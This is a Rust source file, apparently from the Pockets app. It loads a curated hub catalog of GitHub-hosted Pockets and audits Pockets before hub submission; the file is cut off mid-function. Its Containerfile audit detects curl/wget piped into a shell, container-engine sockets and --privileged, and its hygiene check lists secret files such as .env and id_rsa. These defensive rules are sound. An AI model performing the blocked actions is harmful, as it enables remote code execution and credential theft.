//! Curated Pockets Hub catalog with live repository manifest enrichment and
//! offline bundled fallback.
//!
//! By default Pockets fetches `catalog.json` from
//! `https://raw.githubusercontent.com/runpockets/pockets-hub/main/catalog.json`
//! (overridable via `POCKETS_HUB_URL`). Each entry points to an independent
//! public GitHub Pocket repository (`owner/repo`). Pockets enriches every entry
//! from that repository's live `pocket.yaml` so its title, version, and
//! description match the live Pocket card verbatim, falling back gracefully to
//! the bundled catalog metadata when offline.

use std::path::Path;
use std::sync::OnceLock;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};

use crate::development;
use crate::git;
use crate::github_install::{
    find_existing_project_for_repo, http_client, parse_github_repo, read_response_bounded,
    released_assets, valid_branch_ref, AssetReview, GitHubRepo, GITHUB_API_BASE, RAW_GITHUB_BASE,
};
use crate::manifest::{Architecture, PreviewApi, RuntimeVariable};
use crate::AppContext;

pub const DEFAULT_HUB_CATALOG_URL: &str =
    "https://raw.githubusercontent.com/runpockets/pockets-hub/main/catalog.json";
pub const HUB_REPO_URL: &str = "https://github.com/runpockets/pockets-hub";
const BUNDLED_CATALOG_JSON: &str = include_str!("assets/hub-catalog.json");
const HUB_CACHE_TTL: Duration = Duration::from_secs(15 * 60);
const HUB_FETCH_TIMEOUT: Duration = Duration::from_secs(6);
const MAX_CATALOG_BYTES: usize = 512 * 1024;
const MAX_CATALOG_ENTRIES: usize = 64;

#[derive(Debug, Clone, Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawHubCatalog {
    version: u32,
    #[serde(default)]
    pockets: Vec<RawHubEntry>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawHubEntry {
    repo: String,
    #[serde(default)]
    branch: Option<String>,
    #[serde(default)]
    name: Option<String>,
    #[serde(default)]
    description: Option<String>,
    #[serde(default)]
    category: Option<String>,
    #[serde(default)]
    tags: Vec<String>,
    #[serde(default)]
    verified: bool,
    #[serde(default)]
    memory_budget_bytes: Option<u64>,
    #[serde(default)]
    service_count: Option<u32>,
}

/// One curated Pocket returned to the New Pocket UI.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct HubPocket {
    pub repo: String,
    pub repo_url: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub branch: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub id: Option<String>,
    pub name: String,
    pub description: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub version: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub category: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub tags: Vec<String>,
    pub verified: bool,
    /// `"repo"` when name/description came directly from the repo's live
    /// `pocket.yaml`, or `"catalog"` when falling back to catalog metadata.
    pub metadata_source: String,
    pub host_supported: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub host_error: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub architectures: Vec<Architecture>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub preview_apis: Vec<PreviewApi>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub runtime_variables: Vec<RuntimeVariable>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub existing_project_id: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub memory_budget_bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub service_count: Option<u32>,
}

/// Response returned by `list_hub_pockets`.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct HubCatalogResponse {
    /// `"remote"` when fetched from the hub repo, `"bundled"` on fallback.
    pub source: String,
    pub hub_url: String,
    pub pockets: Vec<HubPocket>,
}

struct CachedHub {
    fetched_at: Instant,
    response: HubCatalogResponse,
}

static HUB_CACHE: OnceLock<tokio::sync::Mutex<Option<CachedHub>>> = OnceLock::new();

fn hub_cache() -> &'static tokio::sync::Mutex<Option<CachedHub>> {
    HUB_CACHE.get_or_init(|| tokio::sync::Mutex::new(None))
}

fn resolved_hub_url() -> String {
    if let Ok(raw) = std::env::var("POCKETS_HUB_URL") {
        let trimmed = raw.trim();
        if trimmed.starts_with("https://")
            || trimmed.starts_with("http://127.0.0.1:")
            || trimmed.starts_with("http://localhost:")
        {
            return trimmed.to_owned();
        }
    }
    DEFAULT_HUB_CATALOG_URL.to_owned()
}

fn parse_catalog(bytes: &[u8]) -> Result<RawHubCatalog, String> {
    if bytes.len() > MAX_CATALOG_BYTES {
        return Err("Hub catalog exceeds maximum supported size.".into());
    }
    let catalog: RawHubCatalog =
        serde_json::from_slice(bytes).map_err(|err| format!("Invalid hub catalog JSON: {err}"))?;
    if catalog.version != 1 {
        return Err(format!(
            "Unsupported hub catalog version {}.",
            catalog.version
        ));
    }
    Ok(catalog)
}

fn bundled_catalog() -> RawHubCatalog {
    parse_catalog(BUNDLED_CATALOG_JSON.as_bytes()).expect("bundled hub catalog must be valid")
}

async fn fetch_remote_catalog(
    client: &reqwest::Client,
    url: &str,
) -> Result<RawHubCatalog, String> {
    let response = client
        .get(url)
        .header("Accept", "application/json")
        .send()
        .await
        .map_err(|err| format!("Could not reach Pockets Hub: {err}"))?;
    if !response.status().is_success() {
        return Err(format!(
            "Pockets Hub returned HTTP {}.",
            response.status().as_u16()
        ));
    }
    let bytes = read_response_bounded(
        response,
        MAX_CATALOG_BYTES,
        "Hub catalog exceeds maximum supported size.",
        "Could not read Pockets Hub response",
    )
    .await?;
    parse_catalog(&bytes)
}

fn fallback_pocket(repo: &GitHubRepo, entry: &RawHubEntry) -> HubPocket {
    HubPocket {
        repo: repo.display_slug(),
        repo_url: repo.html_url(),
        branch: repo.branch.clone(),
        id: None,
        name: entry
            .name
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(&repo.repo)
            .to_owned(),
        description: entry
            .description
            .as_deref()
            .map(str::trim)
            .unwrap_or("")
            .to_owned(),
        version: None,
        category: entry
            .category
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_owned),
        tags: entry.tags.clone(),
        verified: entry.verified,
        metadata_source: "catalog".to_owned(),
        host_supported: true,
        host_error: None,
        architectures: Vec::new(),
        preview_apis: Vec::new(),
        runtime_variables: Vec::new(),
        existing_project_id: None,
        memory_budget_bytes: entry.memory_budget_bytes,
        service_count: entry.service_count,
    }
}

async fn enrich_entry(
    client: &reqwest::Client,
    entry: RawHubEntry,
    custom_bases: Option<(&str, &str)>,
) -> Option<HubPocket> {
    let repo = parse_github_repo(&entry.repo)
        .and_then(|r| r.with_branch(entry.branch.as_deref()))
        .ok()?;
    let (raw, api) = custom_bases.unwrap_or((RAW_GITHUB_BASE, GITHUB_API_BASE));
    let assets_result = released_assets(client, raw, api, &repo, AssetReview::Metadata).await;

    match assets_result {
        Ok(assets) => {
            let manifest = assets.manifest;
            let host_error = manifest.validate_host().err();
            let host_supported = host_error.is_none();
            Some(HubPocket {
                repo: repo.display_slug(),
                repo_url: repo.html_url(),
                branch: repo.branch.clone(),
                id: Some(manifest.metadata.id),
                name: manifest.metadata.name,
                description: manifest.metadata.description,
                version: Some(manifest.metadata.version),
                category: entry
                    .category
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(str::to_owned),
                tags: entry.tags,
                verified: entry.verified,
                metadata_source: "repo".to_owned(),
                host_supported,
                host_error,
                architectures: manifest.runtime.architectures,
                preview_apis: manifest.preview_apis,
                runtime_variables: manifest.runtime_variables,
                existing_project_id: None,
                memory_budget_bytes: assets.memory_budget_bytes.or(entry.memory_budget_bytes),
                service_count: assets.service_count.or(entry.service_count),
            })
        }
        Err(_) => Some(fallback_pocket(&repo, &entry)),
    }
}

async fn build_hub_response(
    client: &reqwest::Client,
    hub_url: &str,
    custom_bases: Option<(String, String)>,
) -> HubCatalogResponse {
    let (source, raw_catalog) = match fetch_remote_catalog(client, hub_url).await {
        Ok(catalog) if !catalog.pockets.is_empty() => ("remote".to_owned(), catalog),
        _ => ("bundled".to_owned(), bundled_catalog()),
    };

    let entries: Vec<RawHubEntry> = raw_catalog
        .pockets
        .into_iter()
        .take(MAX_CATALOG_ENTRIES)
        .collect();

    let mut join_set = tokio::task::JoinSet::new();
    for (idx, entry) in entries.into_iter().enumerate() {
        let client = client.clone();
        let bases = custom_bases.clone();
        join_set.spawn(async move {
            let bases_ref = bases.as_ref().map(|(r, a)| (r.as_str(), a.as_str()));
            (idx, enrich_entry(&client, entry, bases_ref).await)
        });
    }

    let mut ordered: Vec<(usize, HubPocket)> = Vec::new();
    while let Some(res) = join_set.join_next().await {
        if let Ok((idx, Some(pocket))) = res {
            ordered.push((idx, pocket));
        }
    }
    ordered.sort_by_key(|(idx, _)| *idx);

    HubCatalogResponse {
        source,
        hub_url: hub_url.to_owned(),
        pockets: ordered.into_iter().map(|(_, p)| p).collect(),
    }
}

fn annotate_existing(ctx: &AppContext, mut response: HubCatalogResponse) -> HubCatalogResponse {
    for pocket in &mut response.pockets {
        if let Ok(repo) =
            parse_github_repo(&pocket.repo).and_then(|r| r.with_branch(pocket.branch.as_deref()))
        {
            pocket.existing_project_id = find_existing_project_for_repo(
                ctx,
                &repo,
                pocket.id.as_deref(),
                Some(&pocket.name),
            );
        }
    }
    response
}

/// Lists curated Pockets from the Pockets Hub (with live `pocket.yaml`
/// metadata from each Pocket's repository and bundled offline fallback).
pub async fn list_hub_pockets(ctx: &AppContext, force: bool) -> Result<HubCatalogResponse, String> {
    let cached_response = if !force {
        let guard = hub_cache().lock().await;
        guard
            .as_ref()
            .filter(|entry| entry.fetched_at.elapsed() < HUB_CACHE_TTL)
            .map(|entry| entry.response.clone())
    } else {
        None
    };

    let base_response = match cached_response {
        Some(resp) => resp,
        None => {
            let hub_url = resolved_hub_url();
            let client = http_client(HUB_FETCH_TIMEOUT)?;
            let resp = build_hub_response(&client, &hub_url, None).await;
            let mut guard = hub_cache().lock().await;
            *guard = Some(CachedHub {
                fetched_at: Instant::now(),
                response: resp.clone(),
            });
            resp
        }
    };

    let ctx_clone = ctx.clone();
    let annotated =
        tokio::task::spawn_blocking(move || annotate_existing(&ctx_clone, base_response))
            .await
            .map_err(|_| "Checking installed Hub Pockets was interrupted.".to_owned())?;
    Ok(annotated)
}

/// One validation check shown in the "Submit to Pockets Hub" drawer.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SubmissionCheck {
    pub id: String,
    pub label: String,
    /// `"pass"`, `"warn"`, `"fail"`, or `"pending"`.
    pub status: String,
    pub detail: String,
}

/// Readiness report returned by `check_hub_submission`.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct HubSubmissionReport {
    pub project_id: String,
    pub pocket_id: String,
    pub pocket_name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub detected_repo: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub resolved_repo: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub detected_branch: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub resolved_branch: Option<String>,
    /// Non-empty when the linked Pocket sits inside a subfolder (e.g. `"pocket"`)
    /// of a parent Git repository rather than being its own Git repository root.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub nested_in_parent_prefix: Option<String>,
    /// Parent repository's GitHub `owner/repo`, when nested inside a parent Git repo.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub parent_repo: Option<String>,
    pub already_in_hub: bool,
    pub ready_to_submit: bool,
    pub remote_verified: bool,
    pub checks: Vec<SubmissionCheck>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub catalog_entry_json: Option<String>,
    pub pr_edit_url: String,
}

const EXCLUDED_AUDIT_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    "venv",
    ".venv",
    "__pycache__",
    "data",
    "dist",
    "target",
];
const FORBIDDEN_SECRET_FILES: &[&str] = &[
    ".env",
    ".env.local",
    ".env.production",
    ".env.development",
    "credentials.json",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
];
const FORBIDDEN_SECRET_EXTS: &[&str] = &["pem", "key", "p12", "pfx"];
const STARTER_PLACEHOLDER_DESCS: &[&str] = &[
    "a small persistent web app you control",
    "a minimal pocket starter",
    "minimal hello pocket",
    "starter pocket",
];

/// Parses a git remote URL (HTTPS or SSH, including `github-*` SSH config host
/// aliases) into a GitHub `owner/repo` slug.
pub(crate) fn parse_git_remote_github_repo(remote: &str) -> Option<GitHubRepo> {
    let trimmed = remote.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Ok(repo) = parse_github_repo(trimmed) {
        if repo.branch.is_none() {
            return Some(repo);
        }
    }
    // ssh://git@github.com/owner/repo[.git]
    if let Some(rest) = trimmed
        .strip_prefix("ssh://git@github.com/")
        .or_else(|| trimmed.strip_prefix("ssh://github.com/"))
    {
        return parse_github_repo(rest).ok().filter(|r| r.branch.is_none());
    }
    // git@github.com:owner/repo[.git] or git@github-<alias>:owner/repo[.git]
    if let Some(after_at) = trimmed.strip_prefix("git@") {
        if let Some((host, path)) = after_at.split_once(':') {
            let host_lower = host.to_ascii_lowercase();
            if host_lower == "github.com" || host_lower.starts_with("github-") {
                return parse_github_repo(path).ok().filter(|r| r.branch.is_none());
            }
        }
    }
    None
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct LocalGitInfo {
    /// GitHub `owner/repo` detected when the linked folder is its own Git root.
    standalone_repo: Option<String>,
    /// Non-default local branch detected for standalone Git roots (e.g. `"pockets"`
    /// on a fork whose `origin/HEAD` points to `master`).
    detected_branch: Option<String>,
    /// Subfolder prefix (e.g. `"pocket"`) when nested inside a parent Git repo.
    nested_in_parent_prefix: Option<String>,
    /// Parent repo's GitHub `owner/repo`, if any (never auto-filled for Hub).
    parent_repo: Option<String>,
}

fn inspect_local_git(folder: &Path) -> LocalGitInfo {
    let Some(git_bin) = git::find_git() else {
        return LocalGitInfo::default();
    };
    let remote = git::run_text(&git_bin, folder, &["remote", "get-url", "origin"])
        .ok()
        .and_then(|url| parse_git_remote_github_repo(&url))
        .map(|r| r.display_slug());
    match git::work_tree_location(&git_bin, folder) {
        git::WorkTreeLocation::Root => {
            let local_branch =
                git::run_text(&git_bin, folder, &["symbolic-ref", "--short", "-q", "HEAD"])
                    .ok()
                    .filter(|b| valid_branch_ref(b));
            let remote_default = git::run_text(
                &git_bin,
                folder,
                &["symbolic-ref", "--short", "-q", "refs/remotes/origin/HEAD"],
            )
            .ok()
            .and_then(|s| s.strip_prefix("origin/").map(str::to_owned))
            .filter(|b| valid_branch_ref(b));
            let detected_branch = local_branch.filter(|branch| match remote_default.as_deref() {
                Some(default_branch) => branch != default_branch,
                None => !matches!(branch.as_str(), "main" | "master"),
            });
            LocalGitInfo {
                standalone_repo: remote,
                detected_branch,
                nested_in_parent_prefix: None,
                parent_repo: None,
            }
        }
        git::WorkTreeLocation::Nested { prefix } => LocalGitInfo {
            standalone_repo: None,
            detected_branch: None,
            nested_in_parent_prefix: Some(prefix),
            parent_repo: remote,
        },
        git::WorkTreeLocation::NotGit => LocalGitInfo::default(),
    }
}

fn is_secret_env_key(key: &str) -> bool {
    let ku = key.to_ascii_uppercase();
    ku.contains("API_KEY")
        || ku.contains("SECRET")
        || ku.contains("TOKEN")
        || ku.contains("PASSWORD")
        || ku.contains("PRIVATE_KEY")
}

fn pipes_download_into_shell(args_lower: &str) -> bool {
    let has_fetcher = args_lower
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_' && c != '-')
        .any(|tok| tok == "curl" || tok == "wget");
    if !has_fetcher {
        return false;
    }
    // Inspect every pipe stage after the first `|` for a shell invocation.
    for segment in args_lower.split('|').skip(1) {
        let first = segment.split_whitespace().next().unwrap_or("");
        let bin = first.rsplit('/').next().unwrap_or(first);
        if matches!(bin, "sh" | "bash" | "zsh" | "dash") {
            return true;
        }
    }
    false
}

/// Audits a `Containerfile` against the same strict security rules enforced by
/// Pockets Hub CI (non-root final USER, no placeholder Containerfile, no
/// curl|sh, no sockets, no hardcoded ENV secrets, no remote ADD).
pub(crate) fn audit_containerfile(text: &str) -> Vec<String> {
    let mut issues = Vec::new();
    if text.trim().is_empty() {
        issues.push("Containerfile is empty.".into());
        return issues;
    }
    if crate::pocketize::is_placeholder_containerfile(text) {
        issues.push(
            "Containerfile is still the unadapted Pockets placeholder; adapt it for your app and remove '# POCKETS-PLACEHOLDER-CONTAINERFILE'."
                .into(),
        );
    }

    let mut logical_lines = Vec::new();
    let mut buf = String::new();
    for raw in text.lines() {
        let trimmed = raw.trim();
        // In Dockerfile/Containerfile syntax, `#` comment lines inside a
        // backslash-continued instruction are ignored without terminating the
        // continuation. Empty lines end any pending continuation.
        if trimmed.starts_with('#') {
            continue;
        }
        if trimmed.is_empty() {
            if !buf.is_empty() {
                logical_lines.push(std::mem::take(&mut buf).trim().to_owned());
            }
            continue;
        }
        if let Some(stripped) = trimmed.strip_suffix('\\') {
            buf.push_str(stripped);
            buf.push(' ');
        } else {
            buf.push_str(trimmed);
            logical_lines.push(std::mem::take(&mut buf).trim().to_owned());
        }
    }
    if !buf.trim().is_empty() {
        logical_lines.push(buf.trim().to_owned());
    }

    let mut from_count = 0usize;
    let mut last_user: Option<String> = None;

    for line in logical_lines {
        let mut parts = line.splitn(2, char::is_whitespace);
        let Some(instr_raw) = parts.next() else {
            continue;
        };
        let args = parts.next().unwrap_or("").trim();
        let instr = instr_raw.to_ascii_uppercase();
        let args_lower = args.to_ascii_lowercase();

        match instr.as_str() {
            "FROM" => {
                from_count += 1;
                last_user = None;
            }
            "USER" => {
                if let Some(spec) = args.split_whitespace().next() {
                    last_user = Some(spec.to_owned());
                }
            }
            "ADD" => {
                if args_lower.contains("http://") || args_lower.contains("https://") {
                    issues.push(
                        "Containerfile must not use 'ADD http(s)://...' for unverified remote downloads."
                            .into(),
                    );
                }
            }
            "RUN" => {
                if pipes_download_into_shell(&args_lower) {
                    issues.push(
                        "Containerfile must not pipe curl/wget directly into a shell.".into(),
                    );
                }
                if args_lower.contains("docker.sock") || args_lower.contains("podman.sock") {
                    issues
                        .push("Containerfile must not reference container engine sockets.".into());
                }
                if args_lower.contains("--privileged") {
                    issues.push("Containerfile must not use --privileged.".into());
                }
            }
            "ENV" => {
                let mut saw_equals = false;
                for token in args.split_whitespace() {
                    if let Some((k, v)) = token.split_once('=') {
                        saw_equals = true;
                        let val = v.trim_matches(|c| c == '"' || c == '\'');
                        if is_secret_env_key(k) && !val.is_empty() && !val.starts_with('$') {
                            issues.push(format!(
                                "Containerfile ENV '{k}' hardcodes a credential; declare it in runtimeVariables instead."
                            ));
                        }
                    }
                }
                // Legacy space-separated `ENV KEY VALUE` syntax.
                if !saw_equals {
                    let mut legacy = args.splitn(2, char::is_whitespace);
                    if let (Some(k), Some(v_raw)) = (legacy.next(), legacy.next()) {
                        let val = v_raw.trim().trim_matches(|c| c == '"' || c == '\'');
                        if is_secret_env_key(k) && !val.is_empty() && !val.starts_with('$') {
                            issues.push(format!(
                                "Containerfile ENV '{k}' hardcodes a credential; declare it in runtimeVariables instead."
                            ));
                        }
                    }
                }
            }
            _ => {}
        }
    }

    if from_count == 0 {
        issues.push("Containerfile must include at least one FROM instruction.".into());
    }
    match last_user {
        None => issues.push(
            "Containerfile must end with a non-root USER instruction (for example, 'USER node')."
                .into(),
        ),
        Some(ref u) => {
            let user_part = u.split(':').next().unwrap_or("").to_ascii_lowercase();
            let is_numeric_zero = user_part.parse::<u32>().is_ok_and(|uid| uid == 0);
            if user_part == "root" || is_numeric_zero || user_part.contains('$') {
                issues.push(
                    "Containerfile final USER must be an explicit non-root user (found root/0 or variable)."
                        .into(),
                );
            }
        }
    }

    issues
}

fn audit_directory_hygiene(root: &Path) -> Vec<String> {
    let mut issues = Vec::new();
    let mut has_readme = false;
    let mut has_license = false;
    let mut pending = vec![(root.to_path_buf(), 0usize)];

    while let Some((dir, depth)) = pending.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let Ok(meta) = std::fs::symlink_metadata(&path) else {
                continue;
            };
            let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
                continue;
            };
            let lower = name.to_ascii_lowercase();
            if meta.is_dir() {
                if !EXCLUDED_AUDIT_DIRS.contains(&name) && depth < 16 {
                    pending.push((path, depth + 1));
                }
                continue;
            }
            if meta.file_type().is_symlink() {
                let rel = path.strip_prefix(root).unwrap_or(&path);
                issues.push(format!(
                    "Remove symbolic link '{}' (Pockets Hub rejects symlinks).",
                    rel.display()
                ));
                continue;
            }
            if depth == 0 {
                if lower == "pockets_readme.md" || lower == "readme.md" || lower == "readme" {
                    has_readme = true;
                }
                if lower == "license" || lower == "license.md" || lower == "license.txt" {
                    has_license = true;
                }
            }
            if FORBIDDEN_SECRET_FILES.contains(&lower.as_str()) {
                let rel = path.strip_prefix(root).unwrap_or(&path);
                issues.push(format!(
                    "Remove secret file '{}' before publishing to GitHub.",
                    rel.display()
                ));
            }
            if let Some(ext) = path.extension().and_then(|e| e.to_str()) {
                if FORBIDDEN_SECRET_EXTS.contains(&ext.to_ascii_lowercase().as_str()) {
                    let rel = path.strip_prefix(root).unwrap_or(&path);
                    issues.push(format!(
                        "Remove key/certificate file '{}' before publishing to GitHub.",
                        rel.display()
                    ));
                }
            }
        }
    }

    if !has_readme {
        issues.push("Add a root POCKETS_README.md or README.md explaining your Pocket.".into());
    }
    if !has_license {
        issues.push("Add a root LICENSE file (e.g. MIT or Apache-2.0).".into());
    }
    issues
}

fn format_version_tag(version: &str) -> String {
    let trimmed = version.trim();
    let bare = trimmed.trim_start_matches(['v', 'V']);
    if bare.is_empty() {
        trimmed.to_owned()
    } else {
        format!("v{bare}")
    }
}

fn format_memory_bytes_human(bytes: u64) -> String {
    const GIB: u64 = 1024 * 1024 * 1024;
    const MIB: u64 = 1024 * 1024;
    if bytes >= GIB {
        if bytes.is_multiple_of(GIB) {
            format!("{} GiB", bytes / GIB)
        } else {
            format!("{:.1} GiB", bytes as f64 / GIB as f64)
        }
    } else {
        format!("{} MiB", bytes / MIB)
    }
}

fn local_memory_override_submission_check(
    project: &crate::projects::Project,
    is_compose: bool,
) -> SubmissionCheck {
    let mut parts = Vec::new();
    for (svc, &bytes) in &project.service_memory_limits {
        parts.push(format!("{svc}: {}", format_memory_bytes_human(bytes)));
    }
    if let Some(bytes) = project.memory_limit_bytes {
        let label = if project.manifest.is_v2() {
            format!("all other services: {}", format_memory_bytes_human(bytes))
        } else {
            format_memory_bytes_human(bytes)
        };
        parts.push(label);
    }
    let summary = parts.join(", ");
    let target_file = if is_compose {
        project
            .manifest
            .v2
            .as_ref()
            .and_then(|v2| v2.compose.as_ref())
            .map(|c| c.file.as_str())
            .unwrap_or("compose.yaml")
    } else {
        "pocket.yaml"
    };
    let detail = if project.manifest.is_v2() {
        format!(
            "Local memory override(s) are active ({summary}) and won't be included when you publish. Save the tuned limits in {target_file} (mem_limit), commit & push, and reset Resources to App default so Hub users get the same headroom."
        )
    } else {
        format!(
            "A local memory override ({summary}) is active in Resources and won't be included when you publish (single-container Pockets default to 512 MiB for Hub users). If your app needs more RAM, consider migrating to v1alpha2 with explicit mem_limit or documenting it in README.md."
        )
    };
    SubmissionCheck {
        id: "memory_overrides".into(),
        label: "Local memory overrides".into(),
        status: "warn".into(),
        detail,
    }
}

/// Evaluates whether a local Pocket meets all strict Pockets Hub submission
/// requirements, optionally verifying the pushed public GitHub repository.
pub async fn check_hub_submission(
    ctx: &AppContext,
    project_id: &str,
    repo_override: Option<String>,
    branch_override: Option<String>,
    verify_remote: bool,
) -> Result<HubSubmissionReport, String> {
    let store = ctx.store();
    let pid = project_id.to_owned();
    let (project, git_info, linked_dir, audit_root) = tokio::task::spawn_blocking(move || {
        let project = store.load(&pid)?;
        let linked = development::linked_folder(&store, &project.id)
            .ok()
            .flatten()
            .filter(|dir| dir.is_dir());
        let git_info = linked.as_deref().map(inspect_local_git).unwrap_or_default();
        let audit_root = linked
            .clone()
            .unwrap_or_else(|| store.source_path(&project.id).unwrap_or_default());
        Ok::<_, String>((project, git_info, linked, audit_root))
    })
    .await
    .map_err(|_| "Checking Hub submission readiness was interrupted.".to_owned())??;

    // For Compose wrappers (whose icon normally lives inside the upstream
    // container image), persist the live-probed/cached favicon into the linked
    // folder so Pockets Hub cards display the icon once committed and pushed.
    let saved_favicon = match linked_dir.as_deref() {
        Some(dir) => crate::favicon::ensure_static_favicon_in_folder(ctx, &project.id, dir).await,
        None => None,
    };

    let detected_repo = git_info.standalone_repo;
    let detected_branch = git_info.detected_branch;
    let nested_in_parent_prefix = git_info.nested_in_parent_prefix;
    let parent_repo = git_info.parent_repo;

    let raw_repo = repo_override
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_owned)
        .or_else(|| detected_repo.clone());

    let parsed_repo = raw_repo.as_deref().map(|raw| {
        let base = parse_github_repo(raw)?;
        match branch_override.as_deref() {
            // Caller explicitly passed a branch value (blank means default branch).
            Some(explicit) => base.with_branch(Some(explicit)),
            // No override passed: inherit detected non-default branch unless repo input already included one.
            None if base.branch.is_none() => base.with_branch(detected_branch.as_deref()),
            None => Ok(base),
        }
    });

    let mut checks = Vec::new();

    // 1. Manifest check
    let desc_lower = project
        .manifest
        .metadata
        .description
        .trim()
        .to_ascii_lowercase();
    let is_placeholder_desc = desc_lower.contains("__pocket_")
        || STARTER_PLACEHOLDER_DESCS
            .iter()
            .any(|p| desc_lower == *p || desc_lower.starts_with(p));
    if is_placeholder_desc {
        checks.push(SubmissionCheck {
            id: "manifest".into(),
            label: "pocket.yaml manifest".into(),
            status: "fail".into(),
            detail: "Update metadata.description in pocket.yaml from the starter placeholder."
                .into(),
        });
    } else if project.manifest.runtime.architectures.len() < 2 {
        checks.push(SubmissionCheck {
            id: "manifest".into(),
            label: "pocket.yaml manifest".into(),
            status: "warn".into(),
            detail: format!(
                "Valid manifest ({}), currently targets only {}. Consider declaring [arm64, amd64] for Mac & Linux users.",
                format_version_tag(&project.manifest.metadata.version),
                project
                    .manifest
                    .runtime
                    .architectures
                    .iter()
                    .map(|a| a.as_str())
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        });
    } else {
        checks.push(SubmissionCheck {
            id: "manifest".into(),
            label: "pocket.yaml manifest".into(),
            status: "pass".into(),
            detail: format!(
                "Valid manifest (id '{}', {}, arm64 + amd64).",
                project.manifest.metadata.id,
                format_version_tag(&project.manifest.metadata.version)
            ),
        });
    }

    // 2. Containerfile / Compose security & hygiene checks on blocking pool
    let audit_root_clone = audit_root.clone();
    let fallback_cf = project.containerfile.clone();
    let manifest_for_audit = project.manifest.clone();
    let requires_root_cf = project.manifest.requires_root_containerfile();
    let is_compose = project
        .manifest
        .v2
        .as_ref()
        .is_some_and(|v2| v2.compose.is_some());
    let (security_issues, hygiene_issues) = tokio::task::spawn_blocking(move || {
        use std::io::Read;

        let security_issues = if requires_root_cf {
            let cf_path = audit_root_clone.join("Containerfile");
            let cf_text = std::fs::symlink_metadata(&cf_path)
                .ok()
                .filter(|meta| !meta.file_type().is_symlink() && meta.is_file())
                .and_then(|_| std::fs::File::open(&cf_path).ok())
                .and_then(|file| {
                    let mut buf = Vec::new();
                    file.take((128 * 1024 + 1) as u64)
                        .read_to_end(&mut buf)
                        .ok()?;
                    (buf.len() <= 128 * 1024).then_some(buf)
                })
                .and_then(|buf| String::from_utf8(buf).ok())
                .unwrap_or(fallback_cf);
            audit_containerfile(&cf_text)
        } else {
            let mut issues = Vec::new();
            if let Some(compose) = manifest_for_audit
                .v2
                .as_ref()
                .and_then(|v2| v2.compose.as_ref())
            {
                for rel in std::iter::once(&compose.file).chain(&compose.override_files) {
                    let result = crate::compose::load_bounded_compose_yaml(&audit_root_clone, rel)
                        .and_then(|doc| crate::compose::check_inline_secrets(&doc));
                    if let Err(err) = result {
                        issues.push(format!("{rel}: {err}"));
                    }
                }
            }
            match crate::compose::compile_app_plan(
                &manifest_for_audit,
                &audit_root_clone,
                &Default::default(),
                crate::compose::CompileMode::StaticValidation,
            ) {
                Ok(plan) => {
                    for (svc_name, svc) in &plan.services {
                        if let crate::app_plan::ServiceImageSource::LocalBuild {
                            context,
                            containerfile,
                            ..
                        } = &svc.source
                        {
                            let ctx_rel = context.strip_prefix("./").unwrap_or(context).trim_end_matches('/');
                            let cf_name = containerfile.as_deref().unwrap_or("Containerfile");
                            let rel_cf = if ctx_rel.is_empty() || ctx_rel == "." {
                                cf_name.to_owned()
                            } else {
                                format!("{ctx_rel}/{cf_name}")
                            };
                            match crate::compose::read_contained_snapshot_utf8(
                                &audit_root_clone,
                                &rel_cf,
                                &format!("Service '{svc_name}' Containerfile"),
                                256 * 1024,
                            ) {
                                Ok(text) => {
                                    for issue in audit_containerfile(&text) {
                                        issues.push(format!("Service '{svc_name}': {issue}"));
                                    }
                                }
                                Err(_) => issues.push(format!(
                                    "Service '{svc_name}' is missing {cf_name} in build context '{context}'."
                                )),
                            }
                        }
                    }
                }
                Err(err) => issues.push(err),
            }
            issues
        };
        let hygiene_issues = if audit_root_clone.is_dir() {
            audit_directory_hygiene(&audit_root_clone)
        } else {
            vec!["Source folder is unavailable on disk.".into()]
        };
        (security_issues, hygiene_issues)
    })
    .await
    .map_err(|_| "Auditing Pocket files was interrupted.".to_owned())?;

    let (security_label, security_pass_detail) = if requires_root_cf {
        (
            "Containerfile security",
            "Non-root USER set; no unsafe build patterns or hardcoded secrets.",
        )
    } else if is_compose {
        (
            "Compose security",
